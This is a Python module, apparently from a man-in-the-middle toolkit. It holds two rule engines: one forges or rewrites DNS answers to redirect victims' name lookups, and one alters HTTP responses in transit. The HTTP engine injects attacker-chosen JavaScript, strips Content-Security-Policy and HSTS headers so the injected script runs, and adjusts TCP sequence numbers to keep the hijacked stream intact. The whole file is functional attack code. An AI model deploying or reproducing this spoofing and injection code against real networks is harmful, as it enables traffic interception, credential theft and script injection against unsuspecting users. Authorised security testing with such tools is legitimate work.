"""Payload rewriting: DNS answers and HTTP responses.

Two independent rule engines live here, both pure functions over scapy packets
or raw bytes so they can be unit-tested without a live interface.

DNS: matching queries are answered by us and the original query is dropped by
the forwarder (``hijack`` mode), which removes the race against the real
resolver entirely. ``race`` mode forwards the query and also answers it, which
is what bettercap's dns.spoof does and only wins when we are closer.

HTTP: response bodies are rewritten in flight. Content-Length, Content-Encoding
and CSP/HSTS headers are handled so the browser actually runs what we inject.
"""

from __future__ import annotations

import re
import threading
import time
from dataclasses import dataclass, field
from typing import Any, Iterable


# --------------------------------------------------------------------------- #
# DNS
# --------------------------------------------------------------------------- #
class DnsRules:
    """Domain -> IPv4 mapping with wildcard support.

    Patterns are matched case-insensitively against the query name without the
    trailing dot. ``*.example.com`` matches any single-or-multi label suffix but
    not ``example.com`` itself.
    """

    def __init__(self, block_real: bool = True, mode: str = "hijack", ttl: int = 300):
        self._rules: dict[str, str] = {}
        self._exempt: set[str] = set()
        self._lock = threading.RLock()
        self.block_real = block_real
        self.mode = mode
        self.ttl = ttl
        self.enabled = True
        self._hits: dict[str, int] = {}

    # -- rules ------------------------------------------------------------ #
    def add(self, pattern: str, address: str) -> bool:
        import ipaddress
        pattern = (pattern or "").strip().lower().rstrip(".")
        try:
            ipaddress.IPv4Address(address)
        except Exception:
            return False
        if not pattern:
            return False
        with self._lock:
            self._rules[pattern] = address
        return True

    def remove(self, pattern: str) -> None:
        with self._lock:
            self._rules.pop((pattern or "").strip().lower().rstrip("."), None)

    def clear(self) -> None:
        with self._lock:
            self._rules.clear()
            self._hits.clear()

    # -- exemptions ------------------------------------------------------- #
    def exempt(self, pattern: str) -> bool:
        """Never spoof ``pattern`` or its subdomains (wildcard ``*`` included).

        Used by the HTTPS redirect: the target host must still resolve to its
        real address or the browser would be sent back to us in a loop.
        """
        name = (pattern or "").strip().lower().rstrip(".")
        if name.startswith("*."):
            name = name[2:]
        if not name or " " in name:
            return False
        with self._lock:
            self._exempt.add(name)
        return True

    def unexempt(self, pattern: str) -> None:
        name = (pattern or "").strip().lower().rstrip(".")
        if name.startswith("*."):
            name = name[2:]
        with self._lock:
            self._exempt.discard(name)

    def clear_exemptions(self) -> None:
        with self._lock:
            self._exempt.clear()

    def exemptions(self) -> set[str]:
        with self._lock:
            return set(self._exempt)

    def _is_exempt(self, name: str) -> bool:
        with self._lock:
            patterns = list(self._exempt)
        for pattern in patterns:
            if name == pattern or name.endswith("." + pattern):
                return True
        return False

    def snapshot(self) -> dict[str, str]:
        with self._lock:
            return dict(self._rules)

    def has_rules(self) -> bool:
        """Cheap test used on the per-packet fast path (no dict copy)."""
        with self._lock:
            return bool(self._rules)

    def hits(self) -> dict[str, int]:
        with self._lock:
            return dict(self._hits)

    def match(self, qname: str) -> str | None:
        if not self.enabled:
            return None
        name = (qname or "").strip().lower().rstrip(".")
        if not name:
            return None
        if self._is_exempt(name):
            return None
        with self._lock:
            rules = dict(self._rules)
        if name in rules:
            return rules[name]
        parts = name.split(".")
        for i in range(1, len(parts)):
            suffix = ".".join(parts[i:])
            key = "*." + suffix
            if key in rules:
                return rules[key]
        if "*" in rules:
            return rules["*"]
        return None

    def note_hit(self, qname: str) -> None:
        name = (qname or "").strip().lower().rstrip(".")
        with self._lock:
            self._hits[name] = self._hits.get(name, 0) + 1

    # -- packet helpers --------------------------------------------------- #
    @staticmethod
    def _as_list(value: Any) -> list[Any]:
        """Normalise a Scapy DNS question/answer field to a list.

        Scapy represents a single question as a ``DNSQR`` instance but a
        multi-record section as a list-like ``_DNSPacketListField._list``.
        Treating either as the other silently loses the first question (which
        is how DNS names used to come out blank in the log).
        """
        if value is None:
            return []
        if isinstance(value, (list, tuple)):
            return list(value)
        return [value]

    @staticmethod
    def question_names(pkt: Any) -> list[str]:
        try:
            from scapy.layers.dns import DNSQR
        except Exception:
            return []
        if not hasattr(pkt, "haslayer") or not pkt.haslayer("DNS"):
            return []
        dns = pkt["DNS"]
        names: list[str] = []
        for q in DnsRules._as_list(dns.qd)[:32]:
            if not isinstance(q, DNSQR):
                continue
            qname = getattr(q, "qname", None)
            if not qname:
                continue
            if isinstance(qname, bytes):
                try:
                    qname = qname.decode("utf-8", "ignore")
                except Exception:
                    qname = str(qname)
            qname = str(qname).rstrip(".")
            if qname:
                names.append(qname)
        return names

    @staticmethod
    def is_query(pkt: Any) -> bool:
        try:
            return int(pkt["DNS"].qr) == 0 and pkt.haslayer("UDP")
        except Exception:
            return False

    def build_reply(self, pkt: Any, address: str) -> Any | None:
        """Forge a full L2/L3/L4 reply for a captured DNS query (v4 or v6)."""
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, UDP
            from scapy.layers.inet6 import IPv6
            from scapy.layers.dns import DNS, DNSQR, DNSRR
        except Exception:
            return None
        try:
            eth = pkt["Ether"]
            udp = pkt["UDP"]
            dns = pkt["DNS"]
            questions = self._as_list(dns.qd)
            if not questions:
                return None
            q = questions[0]
            qname = q.qname
            qtype = int(q.qtype) if hasattr(q, "qtype") else 1
            qclass = int(q.qclass) if hasattr(q, "qclass") else 1

            # The rule target is an IPv4 address. Answer A queries directly;
            # answer AAAA with NODATA so the client falls back to A instead of
            # receiving an invalid AAAA record.
            if qtype == 1:
                answer = DNSRR(rrname=qname, type=1, ttl=self.ttl, rdata=address)
            elif qtype == 28:
                answer = None
            else:
                return None

            if IPv6 in pkt:
                ip6 = pkt["IPv6"]
                l3 = IPv6(src=ip6.dst, dst=ip6.src, hlim=64)
            elif IP in pkt:
                ip = pkt["IP"]
                l3 = IP(src=ip.dst, dst=ip.src, ttl=64)
            else:
                return None

            resp = (
                Ether(src=eth.dst, dst=eth.src) /
                l3 /
                UDP(sport=udp.dport, dport=udp.sport) /
                DNS(id=dns.id, qr=1, aa=1, rd=dns.rd, ra=1,
                    qd=DNSQR(qname=qname, qtype=qtype, qclass=qclass),
                    an=[] if answer is None else answer)
            )
            return resp
        except Exception:
            return None

    def rebuild_response(self, pkt: Any) -> Any | None:
        """Return a new response packet with our answers substituted.

        Scapy rebuilds the RR list from the wire representation on access, so
        editing ``an.rdata`` in place does not survive a re-read. Rebuilding the
        DNS layer is the only reliable way, and it also lets us replace CNAME
        chains and NXDOMAIN answers with a single A record.
        """
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, UDP
            from scapy.layers.inet6 import IPv6
            from scapy.layers.dns import DNS, DNSRR, DNSQR
        except Exception:
            return None
        try:
            if not pkt.haslayer("DNS") or not pkt.haslayer("UDP"):
                return None
            if not (pkt.haslayer("IP") or pkt.haslayer("IPv6")):
                return None
            dns = pkt["DNS"]
            if int(dns.qr) != 1:
                return None
            questions = self._as_list(dns.qd)
            q = questions[0] if questions else None
            if q is None:
                return None
            qname = getattr(q, "qname", b"")
            if isinstance(qname, bytes):
                qname = qname.decode("utf-8", "ignore")
            qname = str(qname).rstrip(".")
            qtype = int(getattr(q, "qtype", 1) or 1)

            answers: list[Any] = []
            target = self.match(qname)
            if target:
                if qtype == 28:
                    # Our rule target is IPv4. Answer the AAAA query with
                    # empty NODATA so the client falls back to the A record
                    # instead of trusting a bogus AAAA value.
                    answers = []
                elif qtype == 1:
                    answers.append(DNSRR(rrname=q.qname, type=1, rclass=1,
                                         ttl=self.ttl, rdata=target))
                else:
                    answers = []
            else:
                records = self._as_list(dns.an)[:64]
                for an in records:
                    rtype = int(getattr(an, "type", 0) or 0)
                    rname = getattr(an, "rrname", b"")
                    if isinstance(rname, bytes):
                        rname = rname.decode("utf-8", "ignore")
                    rname_s = str(rname).rstrip(".")
                    address = self.match(rname_s) if rtype == 1 else None
                    if address:
                        answers.append(DNSRR(rrname=an.rrname, type=1, rclass=1,
                                             ttl=self.ttl, rdata=address))
                    else:
                        answers.append(an)
                if len(answers) == 1 and records and answers[0] is records[0]:
                    return None  # nothing matched

            eth, udp = pkt["Ether"], pkt["UDP"]
            if IPv6 in pkt:
                ip6 = pkt["IPv6"]
                l3 = IPv6(src=ip6.src, dst=ip6.dst, hlim=ip6.hlim)
            else:
                ip = pkt["IP"]
                l3 = IP(src=ip.src, dst=ip.dst, ttl=ip.ttl)
            new_dns = DNS(id=dns.id, qr=1, opcode=int(getattr(dns, "opcode", 0) or 0),
                          aa=1, rd=dns.rd, ra=1, qd=dns.qd, an=answers)
            return (Ether(src=eth.src, dst=eth.dst) /
                    l3 /
                    UDP(sport=udp.sport, dport=udp.dport) /
                    new_dns)
        except Exception:
            return None

    def rewrite_answers(self, pkt: Any) -> bool:
        """Compatibility shim: rebuild in place by swapping the payload chain."""
        new = self.build_reply if False else self.rebuild_response(pkt)
        if new is None:
            return False
        try:
            under = pkt["DNS"].underlayer
            if under is not None:
                under.remove_payload()
                under.add_payload(new["DNS"])
            return True
        except Exception:
            return False

    @staticmethod
    def _invalidate(pkt: Any) -> None:
        try:
            from scapy.layers.inet import IP, UDP
            if IP in pkt:
                for f in ("len", "chksum"):
                    try:
                        delattr(pkt["IP"], f)
                    except Exception:
                        pass
            if UDP in pkt:
                for f in ("len", "chksum"):
                    try:
                        delattr(pkt["UDP"], f)
                    except Exception:
                        pass
        except Exception:
            pass


# --------------------------------------------------------------------------- #
# HTTP
# --------------------------------------------------------------------------- #
@dataclass
class HttpRules:
    enabled: bool = False
    inject_js: str = ""              # URL, path or inline JS
    inject_inline: bool = True
    replace_text: str = ""
    replace_with: str = ""
    strip_csp: bool = True
    strip_hsts: bool = True
    only_html: bool = True
    max_body: int = 2 * 1024 * 1024

    def injection_html(self) -> str:
        js = (self.inject_js or "").strip()
        if not js:
            return ""
        if js.startswith("<script"):
            return js
        if js.lower().startswith(("http://", "https://", "//", "/")):
            return f'<script src="{js}"></script>'
        return f"<script>{js}</script>"


_HEADER_END = b"\r\n\r\n"


def split_http_response(payload: bytes) -> tuple[dict[str, str], str, bytes] | None:
    """Return (status_line, headers_lower, body) or None if not HTTP."""
    if not payload:
        return None
    if not (payload.startswith(b"HTTP/1.") or payload.startswith(b"HTTP/2")):
        return None
    idx = payload.find(_HEADER_END)
    if idx < 0:
        return None
    head = payload[:idx].decode("latin-1", "replace")
    body = payload[idx + 4:]
    lines = head.split("\r\n")
    status = lines[0] if lines else ""
    headers: dict[str, str] = {}
    order: list[str] = []
    for line in lines[1:]:
        if ":" not in line:
            continue
        k, _, v = line.partition(":")
        headers[k.strip().lower()] = v.strip()
        order.append(k.strip())
    return {"status": status, "order": order}, headers, body


def rebuild_http(status: str, headers: dict[str, str], order: list[str], body: bytes) -> bytes:
    lines = [status]
    for key in order:
        low = key.lower()
        if low not in headers:
            continue
        lines.append(f"{key}: {headers[low]}")
    lines.append("")
    lines.append("")
    return "\r\n".join(lines).encode("latin-1", "replace") + body


def _decompress(body: bytes, encoding: str) -> bytes | None:
    encoding = (encoding or "").lower().strip()
    if not encoding or encoding == "identity":
        return body
    try:
        if encoding == "gzip":
            import gzip
            return gzip.decompress(body)
        if encoding == "deflate":
            import zlib
            try:
                return zlib.decompress(body)
            except zlib.error:
                return zlib.decompress(body, -zlib.MAX_WBITS)
        if encoding == "br":
            try:
                import brotli  # type: ignore
                return brotli.decompress(body)
            except Exception:
                return None
    except Exception:
        return None
    return None


def _compress(body: bytes, encoding: str) -> bytes | None:
    encoding = (encoding or "").lower().strip()
    if not encoding or encoding == "identity":
        return body
    try:
        if encoding == "gzip":
            import gzip
            return gzip.compress(body, 6)
        if encoding == "deflate":
            import zlib
            return zlib.compress(body, 6)
        if encoding == "br":
            try:
                import brotli  # type: ignore
                return brotli.compress(body)
            except Exception:
                return None
    except Exception:
        return None
    return None


def process_response(payload: bytes, rules: HttpRules) -> tuple[bytes, dict[str, Any]] | None:
    """Rewrite a single HTTP response payload.

    Returns (new_payload, info) where info describes what changed, or None when
    the payload was left untouched.
    """
    if not rules.enabled or not payload:
        return None
    parsed = split_http_response(payload)
    if parsed is None:
        return None
    meta, headers, body = parsed
    status = meta["status"]
    order = list(meta["order"])
    info: dict[str, Any] = {"changed": False, "injected": False, "replaced": False,
                            "delta": 0, "status": status}

    changed = False

    # header surgery
    if rules.strip_csp:
        for key in ("content-security-policy", "content-security-policy-report-only",
                    "x-content-security-policy"):
            if key in headers:
                headers.pop(key, None)
                order = [k for k in order if k.lower() != key]
                changed = True
    if rules.strip_hsts and "strict-transport-security" in headers:
        headers.pop("strict-transport-security", None)
        order = [k for k in order if k.lower() != "strict-transport-security"]
        changed = True

    ctype = (headers.get("content-type") or "").lower()
    is_html = "text/html" in ctype or "application/xhtml" in ctype
    encoding = headers.get("content-encoding", "")

    inject = rules.injection_html()
    want_body_edit = bool(inject) or (rules.replace_text and rules.replace_text in
                                      body.decode("latin-1", "ignore"))

    if want_body_edit and (is_html or not rules.only_html):
        if len(body) > rules.max_body:
            return None
        raw = _decompress(body, encoding) if encoding else body
        if raw is None:
            return None
        new_raw = raw

        if inject:
            snippet = inject.encode("utf-8", "replace")
            lower = new_raw.lower()
            pos = lower.rfind(b"</body>")
            if pos >= 0:
                new_raw = new_raw[:pos] + snippet + new_raw[pos:]
            else:
                new_raw = new_raw + snippet
            info["injected"] = True
            changed = True

        if rules.replace_text:
            src = rules.replace_text.encode("utf-8", "replace")
            dst = (rules.replace_with or "").encode("utf-8", "replace")
            if src in new_raw:
                new_raw = new_raw.replace(src, dst)
                info["replaced"] = True
                changed = True

        if changed:
            if encoding:
                recompressed = _compress(new_raw, encoding)
                if recompressed is None:
                    # cannot re-encode: drop the encoding claim and send plain
                    headers.pop("content-encoding", None)
                    order = [k for k in order if k.lower() != "content-encoding"]
                    body = new_raw
                else:
                    body = recompressed
            else:
                body = new_raw

    if not changed:
        return None

    headers["content-length"] = str(len(body))
    if "content-length" not in [k.lower() for k in order]:
        order.append("content-length")

    new_payload = rebuild_http(status, headers, order, body)
    info["changed"] = True
    info["delta"] = len(new_payload) - len(payload)
    return new_payload, info


# --------------------------------------------------------------------------- #
# TCP stream sequence repair
# --------------------------------------------------------------------------- #
class StreamAdjuster:
    """Tracks per-direction byte deltas so injected content does not desync.

    When we lengthen a server->client payload by N bytes, every later segment
    from that server must advance its sequence by N, and every client ACK must
    acknowledge N more. Same in the other direction.
    """

    def __init__(self):
        self._offsets: dict[tuple, int] = {}
        self._lock = threading.Lock()

    @staticmethod
    def key(src: str, sport: int, dst: str, dport: int) -> tuple:
        return (src, int(sport), dst, int(dport))

    def get(self, src: str, sport: int, dst: str, dport: int) -> int:
        with self._lock:
            return self._offsets.get(self.key(src, sport, dst, dport), 0)

    def add(self, src: str, sport: int, dst: str, dport: int, delta: int) -> int:
        if not delta:
            return self.get(src, sport, dst, dport)
        with self._lock:
            k = self.key(src, sport, dst, dport)
            self._offsets[k] = self._offsets.get(k, 0) + delta
            return self._offsets[k]

    def adjust(self, tcp: Any, src: str, sport: int, dst: str, dport: int) -> bool:
        """Apply stored offsets to seq/ack. Returns True if anything changed."""
        fwd = self.get(src, sport, dst, dport)
        rev = self.get(dst, dport, src, sport)
        if not fwd and not rev:
            return False
        try:
            if fwd:
                tcp.seq = (int(tcp.seq) + fwd) & 0xFFFFFFFF
            if rev and int(tcp.flags) & 0x10:  # ACK flag
                tcp.ack = (int(tcp.ack) + rev) & 0xFFFFFFFF
            for f in ("chksum",):
                try:
                    delattr(tcp, f)
                except Exception:
                    pass
            return True
        except Exception:
            return False

    def reset(self) -> None:
        with self._lock:
            self._offsets.clear()
